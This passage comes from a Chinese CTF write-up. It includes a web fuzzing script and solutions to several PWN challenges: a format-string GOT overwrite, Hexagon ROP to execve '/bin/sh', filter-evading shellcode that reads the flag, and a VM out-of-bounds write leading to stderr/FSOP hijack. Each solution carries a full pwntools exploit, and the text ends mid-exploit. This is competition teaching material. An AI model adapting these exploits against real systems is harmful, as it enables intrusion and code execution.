 url 
=
 build_url
(
path
)

 req_headers 
=
 
{
"User-Agent"
:
 UA
}

 
if
 headers
:

 req_headers
.
update
(
headers
)

 r 
=
 SESSION
.
request
(
method
,
 url
,
 params
=
params
,
 data
=
data
,

 headers
=
req_headers
,
 timeout
=
TIMEOUT
,
 allow_redirects
=
False
)

 
return
 r
.
status_code
,
 
len
(
r
.
content
)
,
 r
.
text
[
:
200
]
,
 r
.
headers

def
 
req_with_retry
(
path
,
 method
=
"GET"
,
 params
=
None
,
 data
=
None
,
 headers
=
None
)
:

 last 
=
 
(
None
,
 
0
,
 
""
,
 
{
}
)

 
for
 attempt 
in
 
range
(
RETRIES 
+
 
1
)
:

 
try
:

 
if
 SLEEP_RANGE
:

 time
.
sleep
(
random
.
uniform
(
*
SLEEP_RANGE
)
)

 last 
=
 req
(
path
,
 method
,
 params
,
 data
,
 headers
)

 
if
 last
[
0
]
 
not
 
in
 RETRY_CODES
:

 
return
 last
 
except
 requests
.
RequestException
:

 
pass

 
if
 attempt 
<
 RETRIES
:

 time
.
sleep
(
0.2
 
*
 
(
attempt 
+
 
1
)
)

 
return
 last

# Baselines for different request shapes.

base_root 
=
 req_with_retry
(
""
)

base_query 
=
 req_with_retry
(
""
,
 
"GET"
,
 
{
"_"
:
 
"1"
}
)

base_post 
=
 req_with_retry
(
""
,
 
"POST"
,
 
None
,
 
"a=1&b=2"
,

 
{
"Content-Type"
:
 
"application/x-www-form-urlencoded"
}
)

print
(
"BASE_ROOT:"
,
 base_root
[
0
]
,
 base_root
[
1
]
)

print
(
"BASE_QUERY:"
,
 base_query
[
0
]
,
 base_query
[
1
]
)

print
(
"BASE_POST:"
,
 base_post
[
0
]
,
 base_post
[
1
]
)

def
 
check
(
task
)
:

 path
,
 method
,
 params
,
 data
,
 headers 
=
 task
 
try
:

 
if
 method 
!=
 
"GET"
 
or
 data 
is
 
not
 
None
:

 baseline 
=
 base_post
 
elif
 params
:

 baseline 
=
 base_query
 
else
:

 baseline 
=
 base_root

 code
,
 ln
,
 preview
,
 resp_headers 
=
 req_with_retry
(
path
,
 method
,
 params
,
 data
,
 headers
)

 
# Simple diff: status/length change or interesting keywords

 kw 
=
 
[
"flag"
,
"ctf"
,
"php"
,
"Warning"
,
"Notice"
,
"Fatal"
,
"base64"
]

 hit 
=
 
any
(
k
.
lower
(
)
 
in
 preview
.
lower
(
)
 
for
 k 
in
 kw
)

 
if
 code 
!=
 baseline
[
0
]
 
or
 
abs
(
ln 
-
 baseline
[
1
]
)
 
>
 
50
 
or
 hit
:

 
print
(
f"[!] 
{
method
}
 
{
path
}
 params=
{
params
}
 data=
{
data
}
 code=
{
code
}
 len=
{
ln
}
 preview=
{
preview
.
replace
(
chr
(
10
)
,
'\\n'
)
}
"
)

 
return
 code
 
except
 Exception
:

 
return
 
None

tasks 
=
 
[
]

# Path fuzz

for
 p 
in
 paths
:

 tasks
.
append
(
(
p
,
 
"GET"
,
 
None
,
 
None
,
 
{
"User-Agent"
:
 UA
}
)
)

# Param fuzz on root path (avoid noisy 502 on /index.php)

for
 name
,
 val 
in
 itertools
.
product
(
param_names
,
 param_values
)
:

 tasks
.
append
(
(
""
,
 
"GET"
,
 
{
name
:
 val
}
,
 
None
,
 
{
"User-Agent"
:
 UA
}
)
)

# Param pollution

tasks
.
append
(
(
""
,
 
"GET"
,
 
[
(
"a"
,
"1"
)
,
(
"a"
,
"2"
)
]
,
 
None
,
 
{
"User-Agent"
:
 UA
}
)
)

tasks
.
append
(
(
""
,
 
"GET"
,
 
{
"a[]"
:
"1"
}
,
 
None
,
 
{
"User-Agent"
:
 UA
}
)
)

# Method fuzz on root path

for
 m 
in
 methods
:

 tasks
.
append
(
(
""
,
 m
,
 
None
,
 
"a=1&b=2"
,
 
{
"User-Agent"
:
 UA
,
 
"Content-Type"
:
"application/x-www-form-urlencoded"
}
)
)

# Header triggers

headers_list 
=
 
[

 
{
"User-Agent"
:
 UA
,
 
"Referer"
:
 
"index.php?source=1"
}
,

 
{
"User-Agent"
:
 
"ctf"
}
,

 
{
"User-Agent"
:
 UA
,
 
"X-Forwarded-For"
:
 
"127.0.0.1"
}
,

 
{
"User-Agent"
:
 UA
,
 
"Host"
:
 
"127.0.0.1"
}
,

]

for
 h 
in
 headers_list
:

 tasks
.
append
(
(
""
,
 
"GET"
,
 
None
,
 
None
,
 h
)
)

stats 
=
 Counter
(
)

with
 ThreadPoolExecutor
(
max_workers
=
MAX_WORKERS
)
 
as
 ex
:

 
for
 code 
in
 ex
.
map
(
check
,
 tasks
)
:

 
if
 code 
is
 
not
 
None
:

 stats
[
code
]
 
+=
 
1

print
(
"STATUS_COUNTS:"
,
 
dict
(
stats
)
)
```

得到

LilacCTF{Pyth0n_3_13_N3w_f3A7u@3}

## PWN

### Chuantongxiangyan

存在无限的格式化字符串，没有开got表保护，这里采用爆破栈上的envrion为\x00\x00结尾，可以让格式化字符串使用%hn来写，可以省一个字符来在栈上构造出一个指针指向栈，同时通过一个环境变量指针来写入多个字符，可以通过%x hhn\x00的方式实现任意地址写（好像麻烦了。。有got表地址后直接用%5c这种，昏头了），最终劫持got表为ogg即可。

```python
from
 pwn 
import
 
*

# context(arch='amd64',log_level='debug',terminal=['tmux','splitw','-h'])

context
(
arch
=
'amd64'
,
terminal
=
[
'tmux'
,
'splitw'
,
'-h'
]
)

file
 
=
 
'./pwn'

io 
=
 process
(
file
)

elf 
=
 ELF
(
file
)

# gdb.attach(io)

s 
=
 
lambda
 data 
:
io
.
send
(
data
)

sa 
=
 
lambda
 text
,
data 
:
io
.
sendafter
(
text
,
 data
)

sl 
=
 
lambda
 data 
:
io
.
sendline
(
data
)

sla 
=
 
lambda
 text
,
data 
:
io
.
sendlineafter
(
text
,
 data
)

r 
=
 
lambda
 num
=
4096
 
:
io
.
recv
(
num
)

rl 
=
 
lambda
 
:
io
.
recvline
(
)

ru 
=
 
lambda
 text 
:
io
.
recvuntil
(
text
)

uu32 
=
 
lambda
 
:
u32
(
io
.
recvuntil
(
b"\xf7"
)
[
-
4
:
]
.
ljust
(
4
,
b"\x00"
)
)

uu64 
=
 
lambda
 
:
u64
(
io
.
recvuntil
(
b"\x7f"
)
[
-
6
:
]
.
ljust
(
8
,
b"\x00"
)
)

inf 
=
 
lambda
 s 
:
info
(
f"
{
s
}
 ==> 0x
{
eval
(
s
)
:
x
}
"
)

while
 
1
:

 
# io = process(file)

 io 
=
 remote
(
'1.95.188.222'
,
8889
)

 pay 
=
 
b'%9$p'
.
ljust
(
8
,
b'\x00'
)

 sa
(
b'Please input: \n'
,
pay
)

 ptr_addr 
=
 
int
(
r
(
14
)
,
16
)
 
&
 
~
0xff

 sa
(
b'Please input: \n'
,
b'%3$p\x00'
)

 stack 
=
 
int
(
r
(
14
)
,
16
)

 inf
(
'stack'
)

 
# 59 

 sa
(
b'Please input: \n'
,
b'%56$p\x00'
)

 bbb 
=
 
int
(
r
(
14
)
,
16
)

 env1 
=
 stack
+
0x1a8
-
0x10

 env3 
=
 stack 
+
0x1a8

 
if
 
(
(
(
(
stack
+
0x300
)
 
>>
 
8
)
 
&
0xff
)
 
!=
 
0xfe
)
 
and
 
(
(
(
(
stack
+
0x300
)
 
>>
 
8
)
&
0xff
)
 
!=
 
0xff
)
 
:

 io
.
close
(
)

 
continue

 inf
(
'stack'
)

 sa
(
b'Please input: \n'
,
b'%1$p'
)

 elf
.
address 
=
 
int
(
r
(
14
)
,
16
)
-
0x1020
-
0x3000

 bss 
=
 elf
.
address
+
0x4000
+
0x150

 inf
(
'elf.address'
)

 
 sa
(
b'Please input: \n'
,
b'%5$hhn'
.
ljust
(
8
,
b'\x00'
)
+
p64
(
env1
)
)

 
 pay 
=
 
b'%5$hn'
.
ljust
(
8
,
b'a'
)
+
p64
(
(
env3
)
)

 sa
(
b'Please input: \n'
,
pay
)

 size_ 
=
 
0

 
for
 s 
in
 
range
(
6
)
:

 
if
 
(
(
elf
.
got
[
'_exit'
]
>>
(
s
*
8
)
)
&
0xff
)
 
>
 size_
:

 size_ 
=
 
(
(
elf
.
got
[
'_exit'
]
>>
(
s
*
8
)
)
&
0xff
)

 
for
 j 
in
 
range
(
6
)
:

 
print
(
'write exit_got idx==>'
+
hex
(
j
)
)

 
# inf('bbb')

 
# gdb.attach(io,'b *$rebase(0x10bc)')

 
if
 
(
j 
!=
0
)
:

 pay 
=
 
b'1%5$hhn'
.
ljust
(
8
,
b'a'
)
+
p64
(
(
ptr_addr
)
+
(
(
(
(
elf
.
got
[
'_exit'
]
>>
(
(
j
-
1
)
*
8
)
)
&
0xff
)
)
&
0xff
)
)

 sa
(
b'Please input: \n'
,
pay
)

 pay 
=
 
b'%5$hhn'
.
ljust
(
8
,
b'a'
)
+
p64
(
(
ptr_addr
)
+
(
(
(
(
elf
.
got
[
'_exit'
]
>>
(
j
*
8
)
)
&
0xff
)
)
&
0xff
)
)

 sa
(
b'Please input: \n'
,
pay
)

 
else
:

 
for
 i 
in
 
range
(
size_
)
:

 
 pay 
=
 
b'1%5$hhn'
.
ljust
(
8
,
b'a'
)
+
p64
(
(
ptr_addr
)
+
i
)

 sa
(
b'Please input: \n'
,
pay
)

 
 pay 
=
 
b'%5$hhn'
.
ljust
(
8
,
b'a'
)
+
p64
(
(
ptr_addr
)
+
(
(
(
(
elf
.
got
[
'_exit'
]
>>
(
j
*
8
)
)
&
0xff
)
)
&
0xff
)
)

 sa
(
b'Please input: \n'
,
pay
)

 
 pay 
=
 
b'%9$s%11$hhn'
.
ljust
(
8
,
b'\x00'
)

 sa
(
b'Please input: \n'
,
pay
)

 
 
 sa
(
b'Please input: \n'
,
f'%
{
str
(
j
+
1
)
}
c'
.
encode
(
)
+
b'%5$hn'
+
p64
(
env3
)
)

 sa
(
b'Please input: \n'
,
b'%11$p\x00'
)

 got_addr 
=
 
int
(
r
(
14
)
,
16
)

 off 
=
 
(
(
got_addr
-
stack
-
0x178
)
//
8
)
+
5

 pay 
=
 
f'%
{
off
}
$p'
.
encode
(
)
+
b'\x00'

 sa
(
b'Please input: \n'
,
pay
)

 
 sa
(
b'Please input: \n'
,
b'%5$s'
.
ljust
(
8
,
b'\x00'
)
+
p64
(
elf
.
got
[
'read'
]
)
)

 libc_address 
=
 u64
(
r
(
6
)
.
ljust
(
8
,
b'\x00'
)
)
-
0x114840

 ogg 
=
0xebc81
+
libc_address
 addr 
=
 ogg
 inf
(
'ogg'
)

 inf
(
'off'
)

 size_ 
=
 
0

 
for
 s 
in
 
range
(
6
)
:

 
if
 
(
(
ogg
>>
(
s
*
8
)
)
&
0xff
)
 
>
 size_
:

 size_ 
=
 
(
(
ogg
>>
(
s
*
8
)
)
&
0xff
)

 sa
(
b'Please input: \n'
,
b'%5$hn'
.
ljust
(
8
,
b'\x00'
)
+
p64
(
env3
)
)

 
 
for
 j 
in
 
range
(
6
)
:

 
print
(
'write ogg idx==>'
+
hex
(
j
)
)

 
if
 
(
j 
!=
0
)
:

 pay 
=
 
b'1%5$hhn'
.
ljust
(
8
,
b'a'
)
+
p64
(
(
ptr_addr
)
+
(
(
(
(
addr
>>
(
(
j
-
1
)
*
8
)
)
&
0xff
)
)
&
0xff
)
)

 sa
(
b'Please input: \n'
,
pay
)

 pay 
=
 
b'%5$hhn'
.
ljust
(
8
,
b'a'
)
+
p64
(
(
ptr_addr
)
+
(
(
(
(
addr
>>
(
j
*
8
)
)
&
0xff
)
)
&
0xff
)
)

 sa
(
b'Please input: \n'
,
pay
)

 
else
:

 
for
 i 
in
 
range
(
(
size_
)
)
:

 
 pay 
=
 
b'1%5$hhn'
.
ljust
(
8
,
b'a'
)
+
p64
(
(
ptr_addr
)
+
i
)

 sa
(
b'Please input: \n'
,
pay
)

 pay 
=
 
b'%5$hhn'
.
ljust
(
8
,
b'a'
)
+
p64
(
(
ptr_addr
)
+
(
(
(
(
addr
>>
(
j
*
8
)
)
&
0xff
)
)
&
0xff
)
)

 sa
(
b'Please input: \n'
,
pay
)

 pay 
=
 
f'%9$s%
{
off
}
$hhn'
.
encode
(
)
+
b'\x00'

 sa
(
b'Please input: \n'
,
pay
)

 
for
 l 
in
 
range
(
j
)
:

 
 pay 
=
 
b'1%5$hhn'
.
ljust
(
8
,
b'a'
)
+
p64
(
(
bbb
)
+
l
)

 sa
(
b'Please input: \n'
,
pay
)

 
 pay 
=
 
b'%5$hhn'
.
ljust
(
8
,
b'a'
)
+
p64
(
(
bbb
)
+
j
)

 sa
(
b'Please input: \n'
,
pay
)

 sa
(
b'Please input: \n'
,
f'%
{
str
(
j
+
1
)
}
c'
.
encode
(
)
+
b'%11$hhn'
)

 inf
(
'off'
)

 inf
(
'ogg'
)

 inf
(
'got_addr'
)

 
# gdb.attach(io,'b *$rebase(0x10bc)')

 sa
(
b'Please input: \n'
,
b'%5$n'
.
ljust
(
8
,
b'\x00'
)
+
p64
(
elf
.
address
+
0x4030
)
)

 
 
 inf
(
'ptr_addr'
)

 
 inf
(
'stack'
)

 io
.
interactive
(
)
```

### Gate-Way

在 menu_register_service 中输入样例传入栈指针 fp-0x68

进行写操作，没有什么检查导致栈溢出

并且注册后会写进 bss 段中，后续需要使用这段用来栈迁移

0x214F0 处有syscall 可以使用，

并且通过这个 ropgadget 可以控制所有参数 0x21DA0

先在bss段上布置ROP，然后栈迁移过去执行。

```python
from
 pwn 
import
 
*

BASE 
=
 
'/mnt/hgfs/share/_Share22/test/cache/QDSP6/'

QEMU 
=
 BASE 
+
 
'qemu-hexagon'

BIN 
=
 BASE 
+
 
'pwn'

logf 
=
 
open
(
"q.log"
,
 
"wb"
)

# context.log_level = 'debug'

argv0 
=
 
[
QEMU
,
 BIN 
]
,

argv1 
=
 
[
QEMU
,
"-d"
,
"exec,cpu,in_asm"
,
 BIN 
]
,

# p = process(

# [QEMU,"-d","in_asm", BIN ],

# # stderr=logf,

# )

p 
=
 remote
(
'1.95.188.222'
,
8888
)

SYSCALL3_R16_R19 
=
 
0x214F0
 
# r0=r16, r1=r17, r2=r18, r6=r19; trap0(#1)

POP_R16_R17 
=
 
0x26E16

MENU_MAIN_LOOP 
=
 
0x21310

GADGET_FULL_EPI 
=
 
0x21DA0
 
# r17:16=memd(sp+16); r19:18=memd(sp+8); r21:20=memd(sp+0); dealloc_return

p
.
recvuntil
(
b"3. Exit."
)

p
.
sendline
(
b"1"
)
 
p
.
recvuntil
(
b"3. Show Service."
)

p
.
sendline
(
b"1"
)
 
p
.
recvuntil
(
b"Example:"
)

SERVICE_STORAGE 
=
 
0x475F0
 
# bss

prefix 
=
 
b"1:1|"

FRAME1_ADDR 
=
 SERVICE_STORAGE 
+
 
4

FRAME2_OFFSET 
=
 
0x30

FRAME2_ADDR 
=
 FRAME1_ADDR 
+
 FRAME2_OFFSET
BIN_SH_ADDR 
=
 FRAME2_ADDR 
+
 
0x20

fake_stack 
=
 flat
(
{

 
0x00
:
 FRAME2_ADDR
,

 
0x04
:
 GADGET_FULL_EPI
,

 
 
# SP+0 = Offset 8 -> R21:R20

 
# SP+8 = Offset 16 -> R19:R18

 
# SP+16 = Offset 24 -> R17:R16

 
0x08
:
 
b'G'
*
8
,
 
# R21, R20

 
0x10
:
 flat
(
0
,
 
221
)
,
 
# R18=0, R19=221 (execve)

 
0x18
:
 flat
(
BIN_SH_ADDR
,
 
0
)
,
 
# R16=ptr, R17=0

 
# Frame 2

 FRAME2_OFFSET 
+
 
0x00
:
 
0xdeadbeef
,
 
# FP 

 FRAME2_OFFSET 
+
 
0x04
:
 SYSCALL3_R16_R19
,
 
# LR 

 FRAME2_OFFSET 
+
 
0x20
:
 
b"/bin/sh\x00"

}
,
 filler
=
b'\x00'
)

service_payload 
=
 prefix 
+
 fake_stack

print
(
f"Sending payload length: 
{
len
(
service_payload
)
}
"
)

p
.
sendline
(
service_payload
)

p
.
recvuntil
(
b"3. Show Service."
)
 
p
.
sendline
(
b"1"
)
 
p
.
recvuntil
(
b"Example:"
)

pivot_payload 
=
 
b"A"
 
*
 
104

pivot_payload 
+=
 p32
(
FRAME1_ADDR
)
 
# FP

pivot_payload 
+=
 p32
(
GADGET_FULL_EPI
)
 
# LR 

p
.
sendline
(
pivot_payload
)

p
.
interactive
(
)

logf
.
close
(
)
```

### bytezoo

shellcode执行，加了一个check，出现的单字节此处不能超过最高位4bits和最低4位bits

利用 fs(TCB) 中的数据偏移到libc上的syscall;ret;其他的过一下check就行

```python
import
 time

from
 pwn 
import
 
*

from
 ctypes 
import
 
*

from
 LibcSearcher 
import
 
*

import
 shlex

context
.
terminal 
=
 
[
'gnome-terminal'
,
 
'-x'
,
 
'sh'
,
 
'-c'
]

p 
=
 remote
(
'1.95.217.9'
,
8999
)

def
 
generate_shellcode
(
)
:
 
 asm_code 
=
 
""

 
 
# "syscall ; ret"

 asm_code 
+=
 
"mov rbp, qword ptr fs:[0xffffffffffffffc8]\n"

 asm_code 
+=
 
"lea rbp, [rbp - 0x18996A]\n"

 
 
# "flag"

 asm_code 
+=
 
"sub ebx, ebx\n"

 asm_code 
+=
 
"push rbx\n"

 asm_code 
+=
 
"push 0x67616c66\n"

 asm_code 
+=
 
"push rsp\n"

 asm_code 
+=
 
"pop rdi\n"

 asm_code 
+=
 
"mov esi, ebx\n"

 asm_code 
+=
 
"mov edx, ebx\n"

 
 
# sys_open (2)

 asm_code 
+=
 
"push -2\n"

 asm_code 
+=
 
"pop rax\n"

 asm_code 
+=
 
"neg eax\n"

 asm_code 
+=
 
"call rbp\n"

 
 
# sys_sendfile(1, fd, 0, 100)

 asm_code 
+=
 
"mov esi, eax\n"

 asm_code 
+=
 
"push rbx\n"

 asm_code 
+=
 
"pop rdi\n"

 asm_code 
+=
 
"inc edi\n"

 asm_code 
+=
 
"mov edx, ebx\n"

 asm_code 
+=
 
"push 100\n"

 asm_code 
+=
 
"pop rax\n"

 asm_code 
+=
 
"mov r10, rax\n"

 asm_code 
+=
 
"push 40\n"

 asm_code 
+=
 
"pop rax\n"

 asm_code 
+=
 
"call rbp\n"

 
 
return
 asm
(
asm_code
)

shellcode_asm 
=
 generate_shellcode
(
)

p
.
send
(
shellcode_asm
)

p
.
interactive
(
)

'''
libc.so.6 0x71cd6ec91316 syscall 
libc.so.6 0x71cd6ec91335 syscall 
libc.so.6 0x71cd6ec9d4c9 syscall 
libc.so.6 0x71cd6ecec049 syscall 
libc.so.6 0x71cd6ecec059 syscall 
libc.so.6 0x71cd6ecec069 syscall 
libc.so.6 0x71cd6ecec079 syscall 
libc.so.6 0x71cd6ecec089 syscall 
libc.so.6 0x71cd6ecec099 syscall 
libc.so.6 0x71cd6ecec339 syscall 
libc.so.6 0x71cd6ed142b9 syscall 
libc.so.6 0x71cd6ed26ab9 syscall 
libc.so.6 0x71cd6ed27039 syscall 
libc.so.6 0x71cd6ed40e9b syscall 

mov rbp, qword ptr fs:[0xffffffffffffffc8]
*RBP 0x71cd6ee1ac80 ◂— 0x0

'''
```

### na1vm

题目分析

题目给了两个文件，优先分析pwn文件。

main函数先调用fork_signal_setting函数，创建子进程并配置信号处理程序。之后就是循环菜单。

fork_signal_setting函数具体如下，它会注册一个信号（值为35），同时fork一个子进程，关闭所有io再去创建child子进程，child会继承fd句柄，这里关闭了意味着child无法共享父进程的标准输入输出，但是io流程本身还存在。

send_cmd函数会将op+操作数作为信号值传递给子进程，作用是载入这条指令。

vm_run则是将0xFF的op传给子进程，操作数为0，作用是执行先前的载入的指令集合。

继续分析child程序，main函数先调用signal_setting去注册信号处理，之后进入死循环等待信号。

signal_setting还是一样的注册流程，这里初始化了vm结构体。

注册的信号处理函数会判定op是否为0xFF，是就运行vm，否则将指令载入队列。

先查看队列插入流程，这里会判断当前队列中的指令数count是否大于总容量，不大于就会插入队列，这里通过head+tail实现循环队列。因为默认tail从0开始递增并进行循环，所以此处是信任tail的并默认tail不会超出队列范围，从而进行的是先写入后递增。但倘若tail被恶意篡改了，此处的先写入机制就会触发一次恶意写入。

然后进入vm_run，会从循环队列取指令并执行。

指令结构大致如下：

```none
0-31 bit: imm 立即数
32-47 bit: off|key 相对偏移或者加密的key
48-51 bit: dst 目的寄存器编号
52-55 bit: src 源寄存器编号
56-63 bit: op 操作码
```

指令功能大致如下：

```python
PAUSE 
=
 
0x80
 
# 若imm等于vm->secret（该值在最开始初始化为真随机数）

XCHG_STACK 
=
 
0x0
 
# regs[dst] = stack[off] && stack[off] = imm && regs[dst] = stack[off] && regs[src] = imm

GET_STACK 
=
 
0x1
 
# regs[dst] = imm && regs[src] = stack[off]

XORK_ADDI 
=
 
0x2
 
# regs[dst] = regs[src] ^ enc(key) + imm

XORK_SUBI 
=
 
0x3
 
# regs[dst] = regs[src] ^ enc(key) - imm

# 需要注意这里出栈入栈操作，都是先写入或读取再去进行加或减

XOR_RRK_ADDI 
=
 
0x8
 
# *stack++ = regs[src] ^ regs[dst] ^ enc(key) + imm

XOR_RRK_SUBI 
=
 
0x9
 
# *stack++ = regs[src] ^ regs[dst] ^ enc(key) - imm

XOR_RSK_ADDI 
=
 
0xA
 
# regs[dst] = *stack-- ^ regs[src] ^ enc(key) + imm

XOR_RSK_SUBI 
=
 
0xB
 
# regs[dst] = *stack-- ^ regs[src] ^ enc(key) - imm

XORK_GET_STACK_REG 
=
 
0x10
 
# 主要作用就是返回寄存器或者stack值，可以由此泄露elf地址。
```

每次执行结果v1都会被send_signal函数发送给父进程。

父进程的signal_handler函数则会打印结果，从而辅助我们进行数值的调整。

还需要了解到这里有个enc(key)的操作，用来干扰我们的指令操作。encrypt函数结构如下，主要就是进行基于key核传入值得异或运算然后将结果返回，并将key也设置为新结果。

由于key是可控的，我们可以设置为0，这就能使得encrypt函数返回始终是最初的key。然后我们可以通过之前的XORK_ADDI+XORK_GET_STACK_REG指令组合，将imm和寄存器都设置为0，这样返回的就是纯key，再去返回给我们用户即可得到key。当然这一步实际上并不需要，因为后续利用过程中key会被置0。

漏洞分析

漏洞位于XCHG_STACK指令，[(_DWORD*)&task_queue-0x4000, &task_queue)区间是我们的stack空间，这里进行了off的限制，让我们不能操作超过这个空间的内存。但是由于stack操作是基于4字节dword的，这里并没有进行4字节对齐，使得我们可以设置off为0xFFFF，越界写入3个字节。

这里的写入刚好能修改task_queue的head、tail和count。

而先前分析put_task_in_queue函数时可知，tail如果被恶意篡改是能够造成单次越界写入的，故我们可以利用此处的漏洞实现越界写，但是越界写入区间只够修改task_queue和vm结构体。

由此我们可以篡改stack指针亦或者key+secret值。

漏洞利用

首先因为这里获取stack指针（实际指向elf段）的XORK_GET_STACK指令需要得到secret值，secret又默认为随机数，因此我们可以先利用越界写入修改secret，再调用该指令获取elf地址。因为可以修改8字节，因此我们可以把key和secret同时修改。

在执行XOR_RRK_ADDI、XOR_RSK_ADDI等出栈入栈指令时，他们都是通过’!=’来检查边界的，这使得我们只要不在边界上进行操作就仍然可以利用stack劫持实现任意地址读写。

但需要注意一点，由于我们的stack劫持操作实际上也是基于stack本身进行操作的，即我们执行的是如下操作。

```cpp
vm
->
stack 
==
 
&
mem

&
task_queue 
==
 
&
mem 
+
 
0x4000
 
*
 
4

&
vm
->
stack
[
0xFFFF
]
 
==
 
&
task_queue 
-
 
3

padding 
=
 
0x0

head 
=
 
0x0

tail 
=
 
0xff

count 
=
 
0x0

off 
=
 
0xFFFF
 # 
short
类型，最大值为
0xFFFF

vm
->
stack
[
off
]
 
=
 padding 
|
 
(
head 
<<
 
0x8
)
 
|
 
(
tail 
<<
 
0x10
)
 
|
 
(
count 
<<
 
0x18
)

&
task_queue
->
insts
[
tail
]
 
==
 
&
vm
->
stack

put_task_in_queue
(
any_addr
)
 
==
 vm
->
stack 
=
 any_addr
```

而我们的off是short类型，最大为0xFFFF，这意味着如果我们的vm->stack指针不能刚好满足 vm->stack >= &mem && vm->stack < &task_queue 就无法篡改tail进行二次越界写入。即在不能恢复stack的情况，只能进行一次任意地址读写。

经过分析可以看到mem之上刚好是我们的io指针，我们可以将stack迁移到stderr+4这个位置（因为出栈操作是先取后减），再利用两次取指令从而获取stderr指针，得到libc基地址。之后我们只需要再push操作入栈恢复stack到mem即可二次构造越界写入篡改stack指针，实现任意地址读写。

综上我们成功实现了libc、elf地址泄露，以及一次任意地址读写的机会，如果迁移vm->stack到environ泄露真实栈地址就没办法再修改vm->stack了，所以无法打environ，只能打stderr劫持的io链了。

我们可以在先前泄露stderr后入栈恢复stack期间，将stderr指针恶意篡改指向我们可控的内存，从而劫持stderr。

触发stderr需要用到exit函数，而在send_signal函数中，如果我们发送信号失败就会进入exit流程，触发stderr链条。

而这里的pid是位于data段可控的，由此我们可以利用最后一次任意地址写修改pid，让其最高位或1（不彻底破坏pid值，后续利用的时候要用到），此时调用sigqueue就会返回错误进入exit再到stderr流程。

最终构造fake_io，实现ROP调用mprotect从而执行shellcode。

在前文分析中我们可以知道，子进程没有继承父进程的标准输入输出，使得我们需要通过它本身的sigqueue通信来返回flag结果到父进程中，这也是我前文没有彻底破坏pid的原因，我们还需要用到它。

exp.py

```python
# Author: 0rb1t

from
 pwn 
import
 
*

import
 os

PAUSE 
=
 
0x80
 
# 若imm等于vm->secret（该值在最开始初始化为真随机数）

XCHG_STACK 
=
 
0x0
 
# regs[dst] = stack[off] && stack[off] = imm && regs[dst] = stack[off] && regs[src] = imm

GET_STACK 
=
 
0x1
 
# regs[dst] = imm && regs[src] = stack[off]

XORK_ADDI 
=
 
0x2
 
# regs[dst] = regs[src] ^ enc(key) + imm

XORK_SUBI 
=
 
0x3
 
# regs[dst] = regs[src] ^ enc(key) - imm

XOR_RRK_ADDI 
=
 
0x8
 
# *stack++ = regs[src] ^ regs[dst] ^ enc(key) + imm

XOR_RRK_SUBI 
=
 
0x9
 
# *stack++ = regs[src] ^ regs[dst] ^ enc(key) - imm

XOR_RSK_ADDI 
=
 
0xA
 
# regs[dst] = *stack-- ^ regs[src] ^ enc(key) + imm

XOR_RSK_SUBI 
=
 
0xB
 
# regs[dst] = *stack-- ^ regs[src] ^ enc(key) - imm

XORK_GET_STACK 
=
 
0x10
 
# 主要作用就是返回寄存器或者stack值，可以由此泄露elf地址。

def
 
gen_code
(
op
,
 imm 
=
 
0
,
 r0 
=
 
0
,
 r1 
=
 
0
,
 off 
=
 
0
)
:

 
global
 code
 code 
+=
 p32
(
imm
)
 
+
 p16
(
off
)
 
+
 p8
(
r0 
|
 
(
r1 
<<
 
4
)
)
 
+
 p8
(
op
)

def
 
send_code
(
)
:

 
global
 code
 
for
 i 
in
 
range
(
0
,
 
len
(
code
)
,
 
8
)
:

 ins 
=
 u64
(
code
[
i
:
i
+
8
]
)

 p
.
sendlineafter
(
'> \n'
,
 
'1'
)

 p
.
sendlineafter
(
'$ \n'
,
 
str
(
ins 
>>
 
56
)
)

 p
.
sendline
(
str
(
ins 
&
 
(
0xFFFFFFFFFFFFFF
)
)
)

 p
.
recvuntil
(
'd.\n'
)

def
 
run_code
(
clean 
=
 
True
)
:

 p
.
sendlineafter
(
'> \n'
,
 
'2'
)

 
if
 clean
:

 
global
 code
 code 
=
 
b''

debug 
=
 
int
(
sys
.
argv
[
1
]
)

libc 
=
 ELF
(
'./lib/libc.so.6'
)

# p = remote('1.95.217.9', 9000)

p 
=
 process
(
'./pwn'
)

context
.
arch 
=
 
'amd64'

pause
(
)

if
 debug
:

 proc_name 
=
 
"child"

 pid 
=
 
int
(
os
.
popen
(
f"pgrep -n 
{
proc_name
}
"
)
.
read
(
)
)

 gdb
.
attach
(
pid
,
 
'handle SIG35 nostop noprint pass'
)

 pause
(
)

code 
=
 
b''

# 修改tail

gen_code
(
XCHG_STACK
,
 
(
0x418
+
0x4c
)
//
8
 
<<
 
0x10
,
 
1
,
 
1
,
 
0xFFFF
)

send_code
(
)

run_code
(
)

# 将key+secret改为0

code 
=
 
b''

gen_code
(
0
)

send_code
(
)

# 泄露vm->stack指针即elf地址

gen_code
(
XORK_GET_STACK
,
 
0
,
 
1
,
 
0
,
 
0
)

send_code
(
)

run_code
(
)

p
.
recvuntil
(
'sult: 0'
)

p
.
recvuntil
(
'sult: '
)

base 
=
 
int
(
p
.
recvline
(
)
)
-
0x4060

print
(
'elf:'
,
 
hex
(
base
)
)

stderr 
=
 base 
+
 
0x4040

# 不清楚什么原因debug这里必须要sendline一次

if
 debug
:

 p
.
sendline
(
)

# 二次修改tail使其指向vm->stack，因为先前修改了head、tail、count，这里需要多填充一个指令，后面相关操作都是这个原因。

code 
=
 
b''

gen_code
(
0
)

gen_code
(
XCHG_STACK
,
 
(
0x418
+
0x40
)
//
8
 
<<
 
0x10
,
 
1
,
 
1
,
 
0xFFFF
)

send_code
(
)

run_code
(
)

# 篡改vm->stack为&stderr+4

code 
=
 p64
(
stderr
+
4
)

send_code
(
)

fake_io_addr 
=
 base 
+
 
0x4060

# 泄露libc地址，同时劫持stderr指针指向可控内存

gen_code
(
XOR_RSK_ADDI
,
 
0
,
 
2
,
 
4
,
 
0
)

gen_code
(
XOR_RSK_ADDI
,
 
0
,
 
3
,
 
4
,
 
0
)

gen_code
(
XOR_RRK_ADDI
)

gen_code
(
XOR_RRK_ADDI
,
 fake_io_addr 
&
 
(
2
**
32
-
1
)
,
 
4
,
 
4
,
 
0
)

gen_code
(
XOR_RRK_ADDI
,
 fake_io_addr 
>>
 
32
,
 
4
,
 
4
,
 
0
)

send_code
(
)

run_code
(
)

p
.
recvuntil
(
'lt: '
)

p
.
recvline
(
)

if
 debug
:

 p
.
recvuntil
(
'lt: '
)

 p
.
recvline
(
)

p
.
recvuntil
(
'lt: '
)

leak_high 
=
 
int
(
p
.
recvline
(
)
)

p
.
recvuntil
(
'lt: '
)

leak_low 
=
 
int
(
p
.
recvline
(
)
)

libc
.
address 
=
 
(
(
leak_high
<<
32
)
 
|
 leak_low
)
 
-
 
